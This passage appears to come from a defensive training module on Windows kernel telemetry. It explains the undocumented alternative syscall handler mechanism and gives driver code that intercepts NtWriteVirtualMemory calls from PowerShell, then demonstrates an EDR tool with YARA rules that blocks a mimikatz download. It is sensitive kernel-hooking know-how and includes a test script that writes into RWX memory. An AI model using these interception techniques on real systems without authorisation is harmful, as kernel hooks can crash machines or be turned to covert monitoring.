   +0x008 CurrentThread : Ptr64 _KTHREAD
```

Thus, the reason why `KTHREAD` is stored in `gs:188` can be understood as follows:

```shell
_KPCR {    -> GS[0]

   +0x180 Prcb : _KPRCB {    -> GS[180]
		
		+0x008 CurrentThread : Ptr64 _KTHREAD   -> GS[188]
	}
	
}
```

The address of the thread's kernel object (`KTHREAD`) is then stored in `RAX`, and `[RAX+3]` is stored in `DL` (the lower part of `DX`). Next, the function uses the `test` instruction to check whether `DL` equals `0x20`, which means it is verifying that the value at the address `KTHREAD+3` is indeed `0x20`.

The function checks whether the `DebugActive` field, located within the `Header` member of the `KTHREAD` structure, is equal to `0x20`. Since `Header` is located at offset `0x0` of `KTHREAD`, no additional offset adjustment is needed:

```shell
0: kd> dt _KTHREAD Header
nt!_KTHREAD
   +0x000 Header : _DISPATCHER_HEADER

0: kd> dx ((_KTHREAD*)&@$curthread.KernelObject)->Header

	<SNIP>

    [+0x003] DebugActive      : 0x0 [Type: unsigned char]
    [+0x003 ( 0: 0)] ActiveDR7        : 0x0 [Type: unsigned char]
    [+0x003 ( 1: 1)] Instrumented     : 0x0 [Type: unsigned char]
    [+0x003 ( 2: 2)] Minimal          : 0x0 [Type: unsigned char]
    [+0x003 ( 4: 3)] Reserved4        : 0x0 [Type: unsigned char]
    [+0x003 ( 5: 5)] AltSyscall       : 0x0 [Type: unsigned char]
    [+0x003 ( 6: 6)] UmsScheduled     : 0x0 [Type: unsigned char]
    [+0x003 ( 7: 7)] UmsPrimary       : 0x0 [Type: unsigned char]
```

`DebugActive` is a bitmask that represents the state the seven different flags shown above. The value `0x20` corresponds to `00100000` in binary, which indicates that the `AltSyscall` bit is set:

```shell
0x20 = 0b00100000
        ||||||||
        |||||||└─ Bit 0 : ActiveDR7
        ||||||└── Bit 1 : Instrumented
        |||||└─── Bit 2 : Minimal
        ||||└──── Bits 3-4 : Reserved4
        |||└───── Bit 5 : AltSyscall      <-----
        ||└────── Bit 6 : UmsScheduled
        └─────── Bit 7 : UmsPrimary
```

Thus, the function checks whether the `AltSyscall` bit is set for the calling thread. If it is enabled, it loads the address at `PsAltSystemCallHandlers + 0x8` into `RAX`. `RAX` is then executed via `guard_dispatch_icall`, a [Control-Flow Guard (CFG)](https://learn.microsoft.com/en-us/windows/win32/secbp/control-flow-guard) function that ensures the integrity of the target address before transferring control.

`PsAltSystemCallHandlers` is an array of 8-byte values. `PsAltSystemCallHandlers + 0x8`, which corresponds to `PsAltSystemCallHandlers[1]`, is currently null, as no alternative handler has been defined so far. Regarding `PsAltSystemCallHandlers[0]`, it already contains the address of the handler `nt!PsPicoAltSystemCallDispatch`.

```shell
0: kd> dqs nt!PsAltSystemCallhandlers L2
fffff800`2dafc798  fffff800`2d381180 nt!PsPicoAltSystemCallDispatch
fffff800`2dafc7a0  00000000`00000000
```

The logic follows that if we set `PsAltSystemCallHandlers[1]` to hold the address of our callback and enable the `AltSyscall` flag for a thread, it will `consistently call our callback` for each system call it makes from user mode.

There is a bit in the `EPROCESS` structure called `AltSyscall`. When this bit is enabled for a process, `all threads created by the process` will have the `AltSyscall` bit enabled in the `Header` member of their `KTHREAD` object:

```shell
0: kd> dt _EPROCESS AltSyscall
ntdll!_EPROCESS
   +0x87c AltSyscall : Pos 25, 1 Bit
```

To activate this bit in the `EPROCESS` structure, we can use the undocumented but exported function [ZwSetInformationProcess](https://ntdoc.m417z.com/ntsetinformationprocess):

```cpp
NTSTATUS ZwSetInformationProcess(
	IN HANDLE               ProcessHandle,
	IN PROCESSINFOCLASS     ProcessInformationClass,
	IN PVOID                ProcessInformation,
	IN ULONG                ProcessInformationLength
);
```

The following function, which we will use later, is responsible for activating the `AltSyscall` bit for a process via `ZwSetInformationProcess`. `0x64` corresponds to the constant [ProcessAltSystemCallInformation](https://ntdoc.m417z.com/processinfoclass#processaltsystemcallinformation-100) from the undocumented [PROCESSINFOCLASS](https://ntdoc.m417z.com/processinfoclass) enum, which is passed as a parameter to `ZwSetInformationProcess`.

```cpp
BOOLEAN SetInformationAltSystemCall(HANDLE pid) {

	OBJECT_ATTRIBUTES objAttr;
	CLIENT_ID clientId;
	HANDLE hProcess;
	HANDLE qwPid;	   

	InitializeObjectAttributes(&objAttr, NULL, OBJ_KERNEL_HANDLE, NULL, NULL);

	clientId.UniqueProcess = (HANDLE)pid;
	clientId.UniqueThread = 0;
	hProcess = 0;

	if (NT_SUCCESS(ZwOpenProcess(&hProcess, PROCESS_ALL_ACCESS, &objAttr, &clientId))) {

		qwPid = (HANDLE)clientId.UniqueProcess;

		if (NT_SUCCESS(pZwSetInformationProcess(
			hProcess,
			0x64,   // ProcessAltSystemCallInformation
			&qwPid,   // Target PID
			1
		))) {

			ZwClose(hProcess);
			return STATUS_SUCCESS;
		}
	}

	return STATUS_UNSUCCESSFUL;
}
```

---

## Alternative System Call Handler Registration

In Windows 10 versions compatible with this mechanism (20H1 to 22H2), the exported function `PsRegisterAltSystemCallHandler` allows for registering a callback and filling `PsAltSystemCallHandlers[1]`:

```cpp
typedef NTSTATUS(NTAPI* PsRegisterAltSystemCallHandler)(
	PVOID Handler, 
	LONG HandlerIndex
);
```

However, it does come with certain `pitfalls`. Let's reverse it on IDA to better understand its specifics. Note that each time the [`KeBugCheckEx`](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-kebugcheckex) function is called here, that means it will bring down the system and `cause a BSOD`.

```cpp
__int64 __fastcall PsRegisterAltSystemCallHandler(
  __int64 a1,      // Callback/handler address 
  unsigned int a2  // Supposed index within the PsAltSystemCallHandlers array
)
{
    __int64 v2;
    struct _KTHREAD *CurrentThread;

    v2 = (int)a2;    // v2 takes the index value
   
    if ( !a1 || a2 >= 2 )   // Checking if the callback address is NULL or if the array's index is greater than 2
    {
	  KeBugCheckEx(480LL, 2LL, 0LL);  // If so -> BSOD
	  JUMPOUT(0x14090F8F5LL);
    }
  
    if ( !a2 )   // Checking if the array's index is 0
    {
	  KeBugCheckEx(480LL, 3LL, 0LL);   // If so -> BSOD
	  __debugbreak();
    }
    
    CurrentThread = KeGetCurrentThread();   // Retrieval of calling thread
    --CurrentThread->KernelApcDisable;    
    ExAcquirePushLockExclusiveEx(&PsAltSystemCallRegistrationLock, 0LL);
   
    if ( PsAltSystemCallHandlers[v2] )    // Checking if PsAltSystemCallHandlers[v2] is already filled and has an existent address
    {
	  ExReleasePushLockEx(&PsAltSystemCallRegistrationLock);
	  KeLeaveCriticalRegion();
	  KeBugCheckEx(480LL, 1LL, PsAltSystemCallHandlers[v2]);   // If so -> BSOD
	  __debugbreak();
    }
  
    PsAltSystemCallHandlers[v2] = a1;   // Assigning the handler address to PsAltSystemCallHandlers[v2]
    ExReleasePushLockEx(&PsAltSystemCallRegistrationLock);
    KeLeaveCriticalRegionThread(KeGetCurrentThread());
    return 0LL;
}
```

The function is short, but it demonstrates something important: `we can only set one callback`, and it must be placed at index `1` of the `PsAltSystemCallHandlers` array. It cannot be set to `0` or greater than or equal to `2`. The first argument of the function (`a1`) is the address of the callback we want to register, and (`a2`) is the index in the array. Even though the function seems to give the "choice" of the index, the only valid option is index `1`.

Additionally, `we cannot overwrite` the value of `PsAltSystemCallHandlers[1]` if it is already set; it can only be set if its value is null, i.e. if it is empty, and `PsAltSystemCallHandlers[0]` cannot be overwritten in any case.

```shell
0: kd> dqs nt!PsAltSystemCallhandlers L2
fffff800`2dafc798  fffff800`2d381180 nt!PsPicoAltSystemCallDispatch   -> PsAltSystemCallhandlers[0]
fffff800`2dafc7a0  00000000`00000000                                  -> PsAltSystemCallhandlers[1]
```

<div class="alert alert-danger fade show" role="alert">
	<i class="mdi mdi-information-outline mr-2"></i>If we do not follow the function's specifications, a bug check will be triggered, leading to a Blue Screen Of Death (BSOD).
</div>


---

## Alternative System Call Handler Function Prototype

An alternative system call handler receives a pointer to the `TrapFrame` of the thread that initiated the system call and returns a boolean value. Below is the function's prototype to follow for an alternative handler:

```cpp
BOOLEAN SyscallHandler(PKTRAP_FRAME trapFrame) {
	
}
```

As we previously discussed in this module, a `TrapFrame` is a structure that stores the thread context state when the execution flow switches from user-mode to kernel-mode:

```shell
0: kd> dt _KTRAP_FRAME
ntdll!_KTRAP_FRAME
   +0x000 P1Home           : Uint8B
   +0x008 P2Home           : Uint8B
   +0x010 P3Home           : Uint8B
   +0x018 P4Home           : Uint8B
   +0x020 P5               : Uint8B
   +0x028 PreviousMode     : Char
   +0x028 InterruptRetpolineState : UChar
   +0x029 PreviousIrql     : UChar
   +0x02a FaultIndicator   : UChar
   +0x02a NmiMsrIbrs       : UChar
   +0x02b ExceptionActive  : UChar
   +0x02c MxCsr            : Uint4B
   +0x030 Rax              : Uint8B
   +0x038 Rcx              : Uint8B
   +0x040 Rdx              : Uint8B
   +0x048 R8               : Uint8B
   +0x050 R9               : Uint8B
   +0x058 R10              : Uint8B
   +0x060 R11              : Uint8B
   <SNIP>
```

Initially, this context will allow us to identify which system call was issued by inspecting the value of the `RAX` register. Indeed, the system call identifier for each call in `ntdll.dll`/`gdi32.dll` is passed to `EAX` before the `syscall` instruction occurs:

```shell
0: kd> u ntdll!NtWriteVirtualMemory
ntdll!NtWriteVirtualMemory:
00007fff`faeed790 4c8bd1          mov     r10,rcx
00007fff`faeed793 b83a000000      mov     eax,3Ah    <----
00007fff`faeed798 f604250803fe7f01 test    byte ptr [SharedUserData+0x308 (00000000`7ffe0308)],1
00007fff`faeed7a0 7503            jne     ntdll!NtWriteVirtualMemory+0x15 (00007fff`faeed7a5)
00007fff`faeed7a2 0f05            syscall
00007fff`faeed7a4 c3              ret
00007fff`faeed7a5 cd2e            int     2Eh
00007fff`faeed7a7 c3              ret
```

Secondly, we can also use the `TrapFrame` to access `the arguments` of the system that was issued. According to the [Windows x64 calling convention](https://learn.microsoft.com/en-us/cpp/build/x64-calling-convention?view=msvc-170#parameter-passing), the first four arguments are stored in `RCX`, `RDX`, `R8`, and `R9`, while the remaining arguments are accessible from the stack pointer (`RSP`). Let's suppose we want to intercept the `NtAllocateVirtualMemory` system call. The function takes six arguments:

```cpp
NTSYSCALLAPI NTSTATUS NtAllocateVirtualMemory(
  [in]      HANDLE    ProcessHandle,      // RCX
  [in, out] PVOID     *BaseAddress,       // RDX
  [in]      ULONG_PTR ZeroBits,           // R8
  [in, out] PSIZE_T   RegionSize,         // R9
  [in]      ULONG     AllocationType,     // RSP+0x28
  [in]      ULONG     Protect             // RSP+0x30
);
```

Thus, we can define a handler called `NtAllocateVirtualMemoryHandler`, which will be responsible for analyzing these arguments. `NtAllocateVirtualMemoryHandler` will take `RCX`, `RDX`, `R8`, and `R9` as arguments for the first four parameters, then the value pointed to by `RSP+0x28` for the fifth argument, and `RSP+0x30` for the sixth. N`tAllocateVirtualMemoryHandler` will then be called from `SyscallHandler`, which will be the handler registered at `PsAltSystemCallHandlers[1]`.


```cpp
BOOLEAN SyscallHandler(PKTRAP_FRAME trapFrame) {
  
  	ULONG syscallId = (ULONG)trapFrame->Rax;
  	PULONGLONG pArg5 = (PULONGLONG)((ULONG_PTR)trapFrame->Rsp + 0x28);
	PULONGLONG pArg6 = (PULONGLONG)((ULONG_PTR)trapFrame->Rsp + 0x30);
  
	if(syscallId == NtAllocateVMSyscalID) {
	 	
	  	NtAllocateVirtualMemoryHandler(
		    (HANDLE)trapFrame->Rcx,
			(PVOID*)trapFrame->Rdx,
			trapFrame->R8,
			(SIZE_T*)trapFrame->R9,
			(ULONG)arg5,
			(ULONG)arg6
		);
 
	}
}
```

We can then register the alternative handler `SyscallHandler` using the function `PsRegisterAltSystemCallHandler`:

```cpp
NTSTATUS status = PsRegisterAltSystemCallHandler((PVOID)SyscallHandler, 1);
```

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0"><code>PsRegisterAltSystemCallHandler</code>'s prototype is defined in the kernel-mode version of <code>utils.h</code>.</p>
    </div>
</div>

The following diagram provides a general overview of the alternative system call handlers mechanism at the moment a thread issues a system call, assuming the callback is registered by the `AltSyscalls.sys` driver.

![Diagram of a system call process. User mode shows Process.exe executing mov eax, 0x3A and syscall. In kernel mode, KiSystemCall64 and KiSystemServiceUser handle the call, leading to PsAltSystemCallDispatch and PsAltSystemCallHandlers[1]. AltSyscalls.sys with SyscallHandler sends a pointer to the TrapFrame.](images/module-303-067.png)

Further reading on Alternative Syscall Handlers is available on [this blog post](https://lesnik.cc/hooking-all-system-calls-in-windows-10-20h1/) that explores its implementation in Windows 10 version 20H1. 

Now that we've covered the main aspects and specifics of this fully undocumented technique, let's look at how it can be practically useful for intercepting system calls. Since this technique is already quite complex to master and implement due to all the specific details that need to be considered, we will not attempt to intercept system calls from all processes in this module. Instead, we will focus on a specific set of processes, and that is what we will cover next.


# Leveraging Alternative Syscall Handlers

Now that we have covered the main aspects of the Alternative System Call handler mechanism, let's look at how it can be used in practice.

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">Spawn the targets from the <code>previous section</code> to follow along with this section. You can then connect to them via RDP.</p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **WriteProcessMemory.ps1**: `C:\Kernel-Telemetry-Test\Artifacts\WriteProcessMemory.ps1`
- **beotm.exe**: `C:\Kernel-Telemetry-Test\Tools\beotmv3\beotm.exe`
- **beotm.sys**: `C:\Kernel-Telemetry-Test\Tools\beotmv3\beotm.sys`

---

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The <code>AltSyscalls</code> Visual Studio project (<code>C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers\AltSyscalls.sln</code>) contains all the code demonstrated here.</p>
    </div>
</div>

First, we'll import `utils.h` and declare a prototype for `ZwSetInformationProcess`:

```cpp
#include "utils.h"

typedef NTSTATUS(*ZwSetInformationProcess)(
	HANDLE,
	ULONG,
	PVOID,
	ULONG
);

ZwSetInformationProcess pZwSetInformationProcess = nullptr;
```

The function's address will later be resolved using [MmGetSystemRoutineAddress](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-mmgetsystemroutineaddress).

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><p>
  Since the official and provided version of <code>PROCESSINFOCLASS</code> does not include the undocumented
  <a href="https://github.com/m417z/ntdoc/blob/main/descriptions/processinfoclass.md#processaltsystemcallinformation-100"><code>ProcessAltSystemCallInformation</code></a> constant which corresponds to the value <code>0x64</code>, we redefine the function prototype by using a
  <code>ULONG</code> for the second argument instead of <a href="https://github.com/gabriellandau/PPLFault/blob/c835f98faf596ab9f2ceb362b30a79a1b4808888/NoFault/NoFault.h#L14-L21">the default <code>PROCESSINFOCLASS</code></a>. This simplifies the
  implementation and allows us to directly pass the constant value <code>0x64</code> for
	  <code>ProcessAltSystemCallInformation</code> without having to define a new <code>enum</code>.</p>
    </div>
</div>


We will then declare the `SetInformationAltSystemCall` function, which will be responsible for setting or unsetting the value of `AltSyscall` in a process identified by its PID. As a reminder, all newly created threads of the process will automatically have `AltSyscall` set to `1` in the `Header` member of their `KTHREAD` object if the `EPROCESS.AltSyscall` value of the process they belong to is set to `1`.

```cpp
NTSTATUS SetInformationAltSystemCall(HANDLE pid, ULONG state) {

	OBJECT_ATTRIBUTES objAttr;
	CLIENT_ID clientId;
	HANDLE hProcess;
	HANDLE qwPid;

	InitializeObjectAttributes(&objAttr, NULL, OBJ_KERNEL_HANDLE, NULL, NULL);

	clientId.UniqueProcess = (HANDLE)pid;
	clientId.UniqueThread = 0;
	hProcess = 0;

	if (NT_SUCCESS(ZwOpenProcess(&hProcess, PROCESS_ALL_ACCESS, &objAttr, &clientId))) {

		qwPid = (HANDLE)clientId.UniqueProcess;

		if (NT_SUCCESS(pZwSetInformationProcess(
			hProcess,
			0x64,
			&qwPid,
			state
		))) {

			ZwClose(hProcess);
			return STATUS_SUCCESS;
		}
	}

	return STATUS_UNSUCCESSFUL;
}
```

We want to intercept the [`NtWriteVirtualMemory`](https://ntdoc.m417z.com/ntwritevirtualmemory) system call. To do this, we will define a handler specific to this routine that takes exactly the same arguments as the original function. We will simply display the values of the arguments with which the system call was invoked.

```cpp
VOID NtWriteVirtualMemoryHandler(
	HANDLE ProcessHandle,               // RCX
	PVOID BaseAddress,					// RDX
	PVOID Buffer,						// R8
	ULONG NumberOfBytesToWrite,			// R9
	PULONG NumberOfBytesWritten			// RSP+0x28
) {

	DbgPrint("NtWriteVirtualMemory intercepted !\n \
		\tProcessHandle: %p\n \
		\tBaseAddress: %p\n \
		\tBufferAddress: %p\n \
		\tNumberOfBytesToWrite: %d\n \
		\tNumberOfBytesWritten: %llx\n",
		ProcessHandle,
		BaseAddress,
		Buffer,
		NumberOfBytesToWrite,
		*NumberOfBytesWritten
	);

}
```

Let's now move on to the alternative syscall handler that we will register. This handler needs to know the syscall ID of `NtWriteVirtualMemory` in order to dispatch to the appropriate function. We can retrieve this information from the `RAX` register, as it holds the system call ID.

```shell
0: kd> u ntdll!NtWriteVirtualMemory l2
ntdll!NtWriteVirtualMemory:
00007fff`faeed790 4c8bd1          mov     r10,rcx
00007fff`faeed793 b83a000000      mov     eax,3Ah
```

The syscall ID for `NtWriteVirtualMemory` is `0x3A`. Therefore, we will check whether the syscall ID is equal to this value before dispatching to `NtWriteVirtualMemoryHandler`. We will also specify the five arguments retrieved from the `TrapFrame`: 


```cpp
BOOLEAN AlternativeSyscallHandler(PKTRAP_FRAME trapFrame) {

	ULONG syscallId = (ULONG)trapFrame->Rax;

	if (syscallId == 0x3A) {

		NtWriteVirtualMemoryHandler(
			(HANDLE)trapFrame->Rcx,
			(PVOID)trapFrame->Rdx,
			(PVOID)trapFrame->R8,
			(ULONG)trapFrame->R9,
			(PULONG)(PULONGLONG)((ULONG_PTR)trapFrame->Rsp + 0x28)
		);

	}

	return TRUE;
}
```

We want to intercept only the system calls issued by PowerShell. To achieve this, we will register a callback notification on process creation, where only processes whose names contains "`powershell`" will have their `EPROCESS.AltSyscall` set to `1`. Once created, these processes will be the only ones having threads redirecting their system calls to our handler:

```cpp
void PcreateProcessNotifyRoutineEx(
	PEPROCESS Process,
	HANDLE ProcessId,
	PPS_CREATE_NOTIFY_INFO CreateInfo
)
{
	UNREFERENCED_PARAMETER(Process);
	UNREFERENCED_PARAMETER(ProcessId);

	if (CreateInfo) {

		if (UnicodeStringContains(&CreateInfo->FileObject->FileName, L"powershell")) {
			SetInformationAltSystemCall(ProcessId, 1);
		}

	}
	else {
		SetInformationAltSystemCall(ProcessId, 0);
	}
}
```

We will then define the `DriverUnload` and `DriverEntry` functions, which, in addition to setting the notification callback on process creation, will register the alternative syscall handler using the `PsRegisterAltSystemCallHandler` function. This is also where the pointer to `ZwSetInformationProcess` will be resolved.


```cpp
extern "C" VOID DriverUnload(PDRIVER_OBJECT DriverObject) {

	UNREFERENCED_PARAMETER(DriverObject);

	NTSTATUS status = PsSetCreateProcessNotifyRoutineEx(PcreateProcessNotifyRoutineEx, TRUE);
	if (!NT_SUCCESS(status)) {
		DbgPrint("[-] PsRemoveCreateProcessNotifyRoutineEx failed: %x\n", status);
		return;
	}


	DbgPrint("[*] AltSyscall Driver unloaded!\n");
}

extern "C" NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath) {

	UNREFERENCED_PARAMETER(DriverObject);
	UNREFERENCED_PARAMETER(RegistryPath);

	UNICODE_STRING usZwSetInformationProcess;
	RtlInitUnicodeString(&usZwSetInformationProcess, L"ZwSetInformationProcess");
	pZwSetInformationProcess = (ZwSetInformationProcess)MmGetSystemRoutineAddress(&usZwSetInformationProcess);

	NTSTATUS status = PsSetCreateProcessNotifyRoutineEx(PcreateProcessNotifyRoutineEx, FALSE);
	if (!NT_SUCCESS(status)) {
		DbgPrint("[-] PsSetCreateProcessNotifyRoutineEx failed: %x\n", status);
		return status;
	}

	if (NT_SUCCESS(PsRegisterAltSystemCallHandler(AlternativeSyscallHandler, 1))) {
		DbgPrint("[*] Alternative System Call Handler successfully set!\n");
	}
	else {
		DbgPrint("[!] Error while setting Alternative System Call Handler!\n");
		return STATUS_FAILED_DRIVER_ENTRY;
	}
	

	DbgPrint("[*] AltSyscall Driver loaded!\n");

	DriverObject->DriverUnload = DriverUnload;

	return STATUS_SUCCESS;
}
```

Once compiled, we then deploy the driver on the test machine using the `deploy.ps1` script:

```powershell
PS C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers> .\deploy.ps1 AltSyscalls
```

Once the driver is loaded into the kernel of the remote machine, we notice that the value of `PsAltSystemCallHandlers[1]` now correctly contains the address of our alternative handler, which belongs to the `AltSyscalls.sys` driver:

```shell
0: kd> dqs nt!PsAltSystemCallHandlers L2
fffff800`2dafc798  fffff800`2d381180 nt!PsPicoAltSystemCallDispatch
fffff800`2dafc7a0  fffff800`48e21000 AltSyscalls_20250430_061855!AlternativeSyscallHandler [C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers\AltSyscalls\src\DriverEntry.cpp @ 63]
```

Next, we create a new `powershell.exe` process and switch the debugging context to it:

```shell
0: kd> !process 0n6544 0 
Searching for Process with Cid == 1990
PROCESS ffffb08e54a8e0c0
    SessionId: 1  Cid: 1990    Peb: d72c3f1000  ParentCid: 11cc
    DirBase: 604ef000  ObjectTable: ffffc68d97266c80  HandleCount: 673.
    Image: powershell.exe

0: kd> .process /r /P ffffb08e54a8e0c0
Implicit process is now ffffb08e`54a8e0c0
.cache forcedecodeptes done
<SNIP>
````

We will observe that all of its threads have the `AltSyscall` bit enabled, meaning all of them are subject to having their system calls `redirected` to the registered handler located at `PsAltSystemCallHandlers[1]`:

```shell
0: kd> dx @$curprocess.Threads.Select(t => ((_KTHREAD*)&t.KernelObject)->Header.AltSyscall)

    [0x200c]         : 0x1 [Type: unsigned char]
    [0x1284]         : 0x1 [Type: unsigned char]
    [0x98c]          : 0x1 [Type: unsigned char]
    [0x1cf0]         : 0x1 [Type: unsigned char]
    [0x1ec8]         : 0x1 [Type: unsigned char]
    [0x1760]         : 0x1 [Type: unsigned char]
    [0x12e8]         : 0x1 [Type: unsigned char]
    [0x1e4c]         : 0x1 [Type: unsigned char]
    [0x1a20]         : 0x1 [Type: unsigned char]
    [0x77c]          : 0x1 [Type: unsigned char]
    [0x1c94]         : 0x1 [Type: unsigned char]
    [0xb44]          : 0x1 [Type: unsigned char]
    [0x11c]          : 0x1 [Type: unsigned char]
    [0x138c]         : 0x1 [Type: unsigned char]
    [0x2298]         : 0x1 [Type: unsigned char]
    [0x225c]         : 0x1 [Type: unsigned char]
    [0x218c]         : 0x1 [Type: unsigned char]
    [0x2318]         : 0x1 [Type: unsigned char]
    [0x1dcc]         : 0x1 [Type: unsigned char]
```

The following PowerShell script triggers a virtual memory allocation using `VirtualAlloc` in the caller's process memory space and then writes "ABCD" into it using `WriteProcessMemory`. This script can be found in `C:\Kernel-Telemetry-Test\Artifacts\WriteProcessMemory.ps1` on the test machine.

```powershell
Add-Type @"
using System;
using System.Runtime.InteropServices;

public class Native {
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr GetCurrentProcess();

    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr VirtualAllocEx(IntPtr hProcess, IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);

    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool WriteProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, int nSize, out int lpNumberOfBytesWritten);
}
"@

$proc = [Native]::GetCurrentProcess()
$mem = [Native]::VirtualAllocEx($proc, [IntPtr]::Zero, 0x1000, 0x1000, 0x40)  # MEM_COMMIT, PAGE_EXECUTE_READWRITE
$buf = [byte[]](0x41,0x42,0x43,0x44)  # ABCD
[int]$written = 0
[Native]::WriteProcessMemory($proc, $mem, $buf, $buf.Length, [ref]$written)
```

We proceed to run the `WriteProcessMemory.ps1` script as follows:

```powershell
PS C:\Kernel-Telemetry-Test\Artifacts> .\WriteProcessMemory.ps1
```

Since PowerShell invokes `NtWriteVirtualMemory` through the execution of `WriteProcessMemory.ps1`, we are able to intercept all the system calls issued by `powershell.exe` and display the values of their arguments:

```shell
0: kd> g
[*] Alternative System Call Handler successfully set!
[*] AltSyscall Driver loaded!

NtWriteVirtualMemory intercepted !
 			ProcessHandle: FFFFFFFFFFFFFFFF
 			BaseAddress: 000000BBDA024281
 			BufferAddress: 000000BBDA37BC00
 			NumberOfBytesToWrite: 1
 			NumberOfBytesWritten: fffff802da37bb08

NtWriteVirtualMemory intercepted !
 			ProcessHandle: FFFFFFFFFFFFFFFF
 			BaseAddress: 000000BBDA024281
 			BufferAddress: 000000BBDA37BC00
 			NumberOfBytesToWrite: 1
 			NumberOfBytesWritten: da37bb08

NtWriteVirtualMemory intercepted !
 			ProcessHandle: FFFFFFFFFFFFFFFF
 			BaseAddress: 000000BBDA024281
 			BufferAddress: 000000BBDA379EC0
 			NumberOfBytesToWrite: 1
 			NumberOfBytesWritten: bbda379dc8
```

![Debugging session in WinDbg with PowerShell script execution.](images/module-303-068.png)

We can then read the value of the buffer (`BufferAddress`) that is attempting to be written:

```shell
0: kd> db 000000BBDA379EC0 L4
000001e1`80617180  41 42 43 44                                      ABCD
```

We must be `very cautious` not to unload the driver while there are processes or threads with `AltSyscall` enabled. Doing so will inevitably `cause a BSOD` because threads redirected to the alternative handler will have their flow redirected to `PsAltSystemCallHandlers[1]`, which will no longer point to a valid address. 

To properly stop the interception, we can either restart the machine or `terminate` all processes under the handler (in this case, `powershell.exe`), then nullify the value of `PsAltSystemCallHandlers[1]` using `eq`. Here are the steps to properly unload drivers leveraging alternative system call handlers:

1. Make sure that all the processes concerned by the alternative system call handler (that have the `AltSyscall` bit set to 1) are no longer running. In this case, `all `powershell.exe instances should be terminated`.

2. Set the `PsAltSystemCallHandlers[1]` to `0x0` with the following WinDbg command:

```shell
0: kd> eq PsAltSystemCallHandlers+0x8 0x0
```

3. On the test machine, unload the driver with `undeploy.ps1` (`C:\Kernel-Telemetry-Test\undeploy.ps1`)


<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The <code>PsAltSystemCallHandlers</code> table is protected by <a href="https://medium.com/@boutnaru/the-windows-security-journey-patchguard-kernel-patch-protection-4a2e64fd7357">PatchGuard</a>; therefore, nullifying the address stored in <code>PsAltSystemCallHandlers[1]</code> with WinDbg should only be done when the kernel debugger is active, as PatchGuard is inherently disabled in that state. Otherwise, the kernel will crash with a <code>CRITICAL_STRUCTURE_CORRUPTION</code> error.
	  </p></div>
</div>

---

## Example of Coupling Alternative System Call Handlers with a YARA Engine for Signature-Based Detection

Intercepting system calls originating from user space is one of the most powerful telemetry techniques, as it provides full visibility into real-time events occurring on the system. To demonstrate the effectiveness of this approach in a straightforward way, we will explore how it can be combined with a YARA detection engine. For this purpose, we will use the [BestEdrOfTheMarket (BEOTM)](https://github.com/Xacone/BestEdrOfTheMarket) project. BEOTM implements various defensive techniques, including some discussed in this article. Among these is the interception of three system calls, namely `NtWriteVirtualMemory`, `NtProtectVirtualMemory`, and `NtWriteFile` using the alternative system call handler mechanism. In addition, the BEOTM driver (`beotm.sys`) captures relevant data during interception, constructs a buffer, and sends it to a user-mode process. This user-mode process maintains a YARA rule database and scans each buffer received from the kernel driver. Let's see this mechanism in action.

We can run `beotm.exe` with the following command, and the process will automatically install the driver on the system:

```powershell
PS C:\Kernel-Telemetry-Test\Tools\beotmv3> .\beotm.exe .\beotm.sys .\protection-artifacts\yara\rules\
```

The tool will load all YARA rules from `.\protection-artifacts\yara\rules\`, compile them, and then launch a TUI once we press a key:

```powershell
Driver installed and started successfully!
[*] Loading YARA rules...
         [+] Adding Yara rule: .\protections-artifacts\yara\rules\Multi_AttackSimulation_Blindspot.yar
         [+] Adding Yara rule: .\protections-artifacts\yara\rules\Multi_EICAR.yar
         [+] Adding Yara rule: .\protections-artifacts\yara\rules\Multi_Generic_Threat.yar
         [+] Adding Yara rule: .\protections-artifacts\yara\rules\Multi_Hacktool_Gsocket.yar
         [+] Adding Yara rule: .\protections-artifacts\yara\rules\Multi_Hacktool_Nps.yar
         [+] Adding Yara rule: .\protections-artifacts\yara\rules\Multi_Hacktool_Rakshasa.yar
         [+] Adding Yara rule: .\protections-artifacts\yara\rules\Multi_Hacktool_Stowaway.yar
         [+] Adding Yara rule: .\protections-artifacts\yara\rules\Multi_Hacktool_SuperShell.yar
         [+] Adding Yara rule: .\protections-artifacts\yara\rules\Multi_Ransomware_Akira.yar
         [+] Adding Yara rule: .\protections-artifacts\yara\rules\Multi_Ransomware_BlackCat.yar
         [+] Adding Yara rule: .\protections-artifacts\yara\rules\Multi_Ransomware_Luna.yar
		
		<SNIP>
		 
[*] 360 Yara Rules Loaded & Compiled
Press any key to continue . . .
```

Let's now try to retrieve `mimikatz.exe` from a [remote source](https://github.com/ParrotSec/mimikatz/blob/master/x64/mimikatz.exe) using `wget`. From `PwnBox` or our local machine, launch a simple HTTP server in a directory where `mimikatz.exe` is located:

```shell
python -m http.server 4444
```

Next, we try retrieving `mimikatz`; the PowerShell process initiating the download via `wget` will be automatically terminated, and an alert will be triggered. BEOTM will also display the YARA rule responsible for the detection:

![GIF showcasing the termination of the download process of mimikatz using BEOTM.](images/module-303-069.gif)

This is done by intercepting the [`NtWriteFile`](https://ntdoc.m417z.com/ntwritefile) system call, which is used to write data to files. Whenever data is redirected to disk, BEOTM inspects each buffer being written by leveraging the [NtWriteFileHandler](https://github.com/Xacone/BestEdrOfTheMarket/blob/cf2fc043f62620ed0306c399113dbf9a312adf5e/BestEdrOfTheMarketDriver/src/SyscallsTracing.cpp#L735) function, which captures the data, builds a handler, and forwards it to the user-mode process for further analysis:

```cpp
VOID SyscallsUtils::NtWriteFileHandler(
